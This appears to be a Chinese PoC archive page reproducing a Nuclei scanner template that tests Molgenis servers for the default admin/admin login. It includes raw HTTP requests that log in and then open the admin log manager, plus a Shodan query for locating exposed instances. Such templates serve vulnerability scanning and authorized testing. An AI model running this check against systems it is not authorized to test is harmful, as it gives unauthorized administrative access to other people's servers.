---
title: 'molgenis-default-login: Molgenis - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: molgenis
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/molgenis/molgenis-default-login.yaml
biupoc_url: https://poc.biu.life/ti/1Rsgh1Btu4Kkz1EKWJ_aUUUlruckyvURCH0FDCqKl8bnZEN8MFoTYpCJoj4l_n8JGscaInS7dxCmmq7F
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/molgenis/molgenis-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/12603
- https://s4e.io/tools/molgenis-default-login-scanner
- https://molgenis.gitbooks.io/molgenis/content/guide-authentication.html
- https://molgenis.gitbook.io/molgenis/find-view-query/guide-authentication
- https://projectdiscovery.io/blog/nuclei-templates-april-2026
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/16134828068
- https://molgenis.gitbook.io/molgenis/access-control/guide-users
---

# molgenis-default-login: Molgenis - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1Rsgh1Btu4Kkz1EKWJ_aUUUlruckyvURCH0FDCqKl8bnZEN8MFoTYpCJoj4l_n8JGscaInS7dxCmmq7F) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：molgenis
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Attempts to login to Molgenis using the default credentials (admin/admin). Successful login may indicate a security risk due to unchanged default credentials.

## PoC

```yaml
id: molgenis-default-login

info:
  name: Molgenis - Default Login
  author: ritikchaddha
  severity: high
  description: |
    Attempts to login to Molgenis using the default credentials (admin/admin). Successful login may indicate a security risk due to unchanged default credentials.
  reference:
    - https://molgenis.org/
    - https://github.com/molgenis/molgenis-emx2
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"MOLGENIS"
  tags: molgenis,default-login,exposure,vuln

variables:
  username: 'admin'
  password: 'admin'

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}

      - |
        GET /menu/admin/logmanager HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: header_1
        words:
          - "Set-Cookie: JSESSIONID="

      - type: word
        part: body_2
        words:
          - "Sign out</button>"
          - "Log manager</a>"
        condition: and
# digest: 4a0a004730450220027c1733dd7de1ea7aaeac187608079fecb6d97d9757b0b57fd55469dd9633bf022100a2d69ee3ed391f8cacedfa799df9d39c64616e9a95d64bce11277035e2461668:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_molgenis-default-login-molgenis-default-login.yaml`](../../pocs/2025/2025_molgenis-default-login-molgenis-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/molgenis/molgenis-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/molgenis/molgenis-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/12603
- https://s4e.io/tools/molgenis-default-login-scanner
- https://molgenis.gitbooks.io/molgenis/content/guide-authentication.html
- https://molgenis.gitbook.io/molgenis/find-view-query/guide-authentication
- https://projectdiscovery.io/blog/nuclei-templates-april-2026
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/16134828068
- https://molgenis.gitbook.io/molgenis/access-control/guide-users
